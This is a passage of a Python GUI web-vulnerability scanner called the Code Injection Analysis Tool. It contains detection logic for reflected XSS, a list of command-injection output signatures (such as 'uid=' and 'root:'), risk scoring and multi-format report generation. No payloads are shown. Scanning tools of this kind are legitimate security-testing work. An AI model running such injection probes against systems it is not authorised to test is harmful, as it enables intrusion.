                if payload.lower() in response_text and escaped_payload not in response_text:
                    return True
                    
        elif vuln_type == 'CMD':
            # Command injection indicators
            cmd_indicators = [
                'uid=', 'gid=', 'groups=', 'total ', 'volume in drive',
                'directory of', 'root:', '/bin/', '/usr/', 'windows\\system32'
            ]
            
            for indicator in cmd_indicators:
                if indicator in response_text:
                    return True
        
        return False

    def calculate_risk_level(self, vuln_type, response):
        """Calculate risk level based on vulnerability type and response"""
        if vuln_type == 'SQL':
            if 'database' in response.text.lower() or 'table' in response.text.lower():
                return 'Critical'
            return 'High'
        elif vuln_type == 'CMD':
            return 'Critical'
        elif vuln_type == 'XSS':
            if '<script>' in response.text.lower():
                return 'High'
            return 'Medium'
        return 'Low'

    def store_result(self, target, parameter, payload, vuln_type, response, risk_level):
        """Store scan result in database"""
        cursor = self.conn.cursor()
        cursor.execute('''
            INSERT INTO scan_results 
            (timestamp, target, scan_type, vulnerability_type, parameter, payload, 
             response_code, response_body, risk_level, details)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
        ''', (
            datetime.now(UTC).isoformat(),
            target,
            self.scan_type.get(),
            vuln_type,
            parameter,
            payload,
            response.status_code,
            response.text[:1000],  # Truncate response body
            risk_level,
            f"URL: {response.url}"
        ))
        self.conn.commit()

    def update_results_display(self):
        """Update the results tab with scan findings"""
        # Clear existing results
        for item in self.results_tree.get_children():
            self.results_tree.delete(item)
        
        # Update statistics
        total_tests = len(self.scan_results)
        critical = sum(1 for r in self.scan_results if r['risk_level'] == 'Critical')
        high = sum(1 for r in self.scan_results if r['risk_level'] == 'High')
        medium = sum(1 for r in self.scan_results if r['risk_level'] == 'Medium')
        low = sum(1 for r in self.scan_results if r['risk_level'] == 'Low')
        
        self.stats_labels["Total Tests"].configure(text=str(total_tests))
        self.stats_labels["Vulnerabilities Found"].configure(text=str(len(self.scan_results)))
        self.stats_labels["Critical"].configure(text=str(critical))
        self.stats_labels["High"].configure(text=str(high))
        self.stats_labels["Medium"].configure(text=str(medium))
        self.stats_labels["Low"].configure(text=str(low))
        
        # Add results to tree
        for result in self.scan_results:
            self.results_tree.insert("", "end", values=(
                result['type'],
                result['parameter'],
                result['payload'][:50] + "..." if len(result['payload']) > 50 else result['payload'],
                f"{result['response_code']} ({len(result['response_body'])} chars)",
                result['risk_level']
            ))

    def generate_report(self):
        """Generate comprehensive security report"""
        if not self.scan_results:
            messagebox.showwarning("Warning", "No scan results to report!")
            return
        
        format_type = self.report_format.get()
        timestamp = datetime.now(UTC).strftime('%Y%m%d_%H%M%S')
        
        try:
            if format_type == "PDF":
                filename = f"CIAT_Report_{timestamp}.pdf"
                self.generate_pdf_report(filename)
            elif format_type == "HTML":
                filename = f"CIAT_Report_{timestamp}.html"
                self.generate_html_report(filename)
            elif format_type == "JSON":
                filename = f"CIAT_Report_{timestamp}.json"
                self.generate_json_report(filename)
            elif format_type == "CSV":
                filename = f"CIAT_Report_{timestamp}.csv"
                self.generate_csv_report(filename)
            
            messagebox.showinfo("Success", f"Report generated: {filename}")
            self.log_output(f"📄 Report generated: {filename}")
            
        except Exception as e:
            messagebox.showerror("Error", f"Failed to generate report: {str(e)}")
            self.log_output(f"❌ Report generation failed: {str(e)}")

    def generate_pdf_report(self, filename):
        """Generate PDF report using ReportLab"""
        doc = SimpleDocTemplate(filename, pagesize=A4)
        styles = getSampleStyleSheet()
        story = []
        
        # Title
        title_style = ParagraphStyle(
            'CustomTitle',
            parent=styles['Heading1'],
            fontSize=18,
            spaceAfter=30,
            alignment=1  # Center alignment
        )
        
        story.append(Paragraph("Code Injection Analysis Report", title_style))
        story.append(Spacer(1, 20))
        
        # Report details
        report_info = [
            ["Report Generated:", datetime.now(UTC).strftime('%Y-%m-%d %H:%M:%S UTC')],
            ["Generated By:", "Aayush Shrestha"],
            ["Tool:", "Code Injection Analysis Tool (CIAT)"],
            ["Target:", self.url_entry.get()],
            ["Scan Type:", self.scan_type.get()],
            ["Total Vulnerabilities:", str(len(self.scan_results))]
        ]
        
        info_table = Table(report_info, colWidths=[2*inch, 4*inch])
        info_table.setStyle(TableStyle([
            ('BACKGROUND', (0, 0), (-1, -1), colors.lightgrey),
            ('TEXTCOLOR', (0, 0), (-1, -1), colors.black),
            ('ALIGN', (0, 0), (-1, -1), 'LEFT'),
            ('FONTNAME', (0, 0), (-1, -1), 'Helvetica'),
            ('FONTSIZE', (0, 0), (-1, -1), 10),
            ('BOTTOMPADDING', (0, 0), (-1, -1), 12),
            ('BACKGROUND', (0, 0), (0, -1), colors.grey),
            ('TEXTCOLOR', (0, 0), (0, -1), colors.whitesmoke),
        ]))
        
        story.append(info_table)
        story.append(Spacer(1, 30))
        
        # Vulnerability summary
        story.append(Paragraph("Vulnerability Summary", styles['Heading2']))
        
        # Risk level counts
        critical = sum(1 for r in self.scan_results if r['risk_level'] == 'Critical')
        high = sum(1 for r in self.scan_results if r['risk_level'] == 'High')
        medium = sum(1 for r in self.scan_results if r['risk_level'] == 'Medium')
        low = sum(1 for r in self.scan_results if r['risk_level'] == 'Low')
        
        summary_data = [
            ["Risk Level", "Count"],
            ["Critical", str(critical)],
            ["High", str(high)],
            ["Medium", str(medium)],
            ["Low", str(low)]
        ]
        
        summary_table = Table(summary_data, colWidths=[2*inch, 1*inch])
        summary_table.setStyle(TableStyle([
            ('BACKGROUND', (0, 0), (-1, 0), colors.grey),
            ('TEXTCOLOR', (0, 0), (-1, 0), colors.whitesmoke),
            ('ALIGN', (0, 0), (-1, -1), 'CENTER'),
            ('FONTNAME', (0, 0), (-1, 0), 'Helvetica-Bold'),
            ('FONTSIZE', (0, 0), (-1, 0), 12),
            ('BOTTOMPADDING', (0, 0), (-1, 0), 12),
            ('BACKGROUND', (0, 1), (-1, -1), colors.beige),
            ('GRID', (0, 0), (-1, -1), 1, colors.black)
        ]))
        
        story.append(summary_table)
        story.append(Spacer(1, 30))
        
        # Detailed findings
        story.append(Paragraph("Detailed Findings", styles['Heading2']))
        
        for i, result in enumerate(self.scan_results, 1):
            story.append(Paragraph(f"Finding #{i}", styles['Heading3']))
            
            finding_data = [
                ["Vulnerability Type:", result['type']],
                ["Risk Level:", result['risk_level']],
                ["Parameter:", result['parameter']],
                ["Payload:", result['payload']],
                ["Response Code:", str(result['response_code'])],
                ["Response Preview:", result['response_body'][:200] + "..." if len(result['response_body']) > 200 else result['response_body']]
            ]
            
            finding_table = Table(finding_data, colWidths=[1.5*inch, 4.5*inch])
            finding_table.setStyle(TableStyle([
                ('BACKGROUND', (0, 0), (0, -1), colors.lightgrey),
                ('ALIGN', (0, 0), (-1, -1), 'LEFT'),
                ('FONTNAME', (0, 0), (-1, -1), 'Helvetica'),
                ('FONTSIZE', (0, 0), (-1, -1), 9),
                ('BOTTOMPADDING', (0, 0), (-1, -1), 8),
                ('GRID', (0, 0), (-1, -1), 1, colors.black)
            ]))
            
            story.append(finding_table)
            story.append(Spacer(1, 15))
        
        # Build PDF
        doc.build(story)

    def generate_html_report(self, filename):
        """Generate HTML report"""
        html_content = f"""
        <!DOCTYPE html>
        <html>
        <head>
            <title>Code Injection Analysis Report</title>
            <style>
                body {{ font-family: Arial, sans-serif; margin: 40px; }}
                .header {{ text-align: center; margin-bottom: 30px; }}
                .summary {{ background-color: #f5f5f5; padding: 20px; margin: 20px 0; }}
                .vulnerability {{ border: 1px solid #ddd; margin: 10px 0; padding: 15px; }}
                .critical {{ border-left: 5px solid #d32f2f; }}
                .high {{ border-left: 5px solid #f57c00; }}
                .medium {{ border-left: 5px solid #fbc02d; }}
                .low {{ border-left: 5px solid #388e3c; }}
                table {{ width: 100%; border-collapse: collapse; }}
                th, td {{ border: 1px solid #ddd; padding: 8px; text-align: left; }}
                th {{ background-color: #f2f2f2; }}
            </style>
        </head>
        <body>
            <div class="header">
                <h1>🛡️ Code Injection Analysis Report</h1>
                <p>Generated: {datetime.now(UTC).strftime('%Y-%m-%d %H:%M:%S UTC')}</p>
                <p>By: Aayush Shrestha | Tool: CIAT</p>
            </div>
            
            <div class="summary">
                <h2>📊 Summary</h2>
                <p><strong>Target:</strong> {self.url_entry.get()}</p>
                <p><strong>Scan Type:</strong> {self.scan_type.get()}</p>
                <p><strong>Total Vulnerabilities Found:</strong> {len(self.scan_results)}</p>
            </div>
            
            <h2>🔍 Detailed Findings</h2>
        """
        
        for i, result in enumerate(self.scan_results, 1):
            risk_class = result['risk_level'].lower()
            html_content += f"""
            <div class="vulnerability {risk_class}">
                <h3>Finding #{i} - {result['type']} Injection</h3>
                <p><strong>Risk Level:</strong> {result['risk_level']}</p>
                <p><strong>Parameter:</strong> {result['parameter']}</p>
                <p><strong>Payload:</strong> <code>{html.escape(result['payload'])}</code></p>
                <p><strong>Response Code:</strong> {result['response_code']}</p>
                <p><strong>Response Preview:</strong></p>
                <pre>{html.escape(result['response_body'][:300])}...</pre>
            </div>
            """
        
        html_content += """
        </body>
        </html>
        """
        
        with open(filename, 'w', encoding='utf-8') as f:
            f.write(html_content)

    def generate_json_report(self, filename):
        """Generate JSON report"""
        report_data = {
            "report_info": {
                "generated_at": datetime.now(UTC).isoformat(),
                "generated_by": "Aayush Shrestha",
                "tool": "Code Injection Analysis Tool (CIAT)",
                "target": self.url_entry.get(),
                "scan_type": self.scan_type.get()
            },
            "summary": {
                "total_vulnerabilities": len(self.scan_results),
                "risk_levels": {
                    "critical": sum(1 for r in self.scan_results if r['risk_level'] == 'Critical'),
                    "high": sum(1 for r in self.scan_results if r['risk_level'] == 'High'),
                    "medium": sum(1 for r in self.scan_results if r['risk_level'] == 'Medium'),
                    "low": sum(1 for r in self.scan_results if r['risk_level'] == 'Low')
                }
            },
            "vulnerabilities": self.scan_results
        }
        
        with open(filename, 'w', encoding='utf-8') as f:
            json.dump(report_data, f, indent=2, ensure_ascii=False)

    def generate_csv_report(self, filename):
        """Generate CSV report"""
        import csv
        
        with open(filename, 'w', newline='', encoding='utf-8') as f:
            writer = csv.writer(f)
            writer.writerow(['Type', 'Parameter', 'Payload', 'Response Code', 'Risk Level', 'Response Preview'])
            
            for result in self.scan_results:
                writer.writerow([
                    result['type'],
                    result['parameter'],
                    result['payload'],
                    result['response_code'],
                    result['risk_level'],
                    result['response_body'][:100]
                ])

    def stop_scan(self):
        """Stop the current scan"""
        self.is_scanning = False
        self.scan_finished()
        self.log_output("⏹️ Scan stopped by user")

    def scan_finished(self):
        """Clean up after scan completion"""
        self.is_scanning = False
        self.start_button.configure(state="normal")
        self.stop_button.configure(state="disabled")
        self.progress_bar.set(1.0)
        self.update_status("Scan completed")

    def clear_results(self):
        """Clear all results and output"""
        self.scan_results = []
        self.output_text.delete("1.0", "end")
        
        # Clear results tree
        for item in self.results_tree.get_children():
            self.results_tree.delete(item)
        
        # Reset statistics
        for label in self.stats_labels.values():
            label.configure(text="0")
        
        self.progress_bar.set(0)
        self.update_status("Results cleared")
        self.log_output("🗑️ Results cleared")

    def run(self):
        try:
            print("DEBUG: entering mainloop")
            # Force the window to appear on top
            self.root.attributes('-topmost', True)
            self.root.update()
            self.root.attributes('-topmost', False)
            print("DEBUG: window should be visible now")
            self.root.mainloop()
            print("DEBUG: mainloop exited")
        except KeyboardInterrupt:
            self.log_output("👋 Application closed by user")
        except Exception as e:
            print(f"DEBUG: Error in mainloop: {str(e)}")
        finally:
            if hasattr(self, 'conn'):
                self.conn.close()
            print("DEBUG: app finished")
            input("Press Enter to close...")

def main():
    print("DEBUG: main() started")

    try:
        print("DEBUG: creating CodeInjectionAnalyzer()")
        app = CodeInjectionAnalyzer()

        print("DEBUG: launching app.run()")
        app.run()

    except Exception as e:
        print(f"❌ Fatal error in main(): {e}")
        input("Press Enter to exit...")

if __name__ == "__main__":
    main()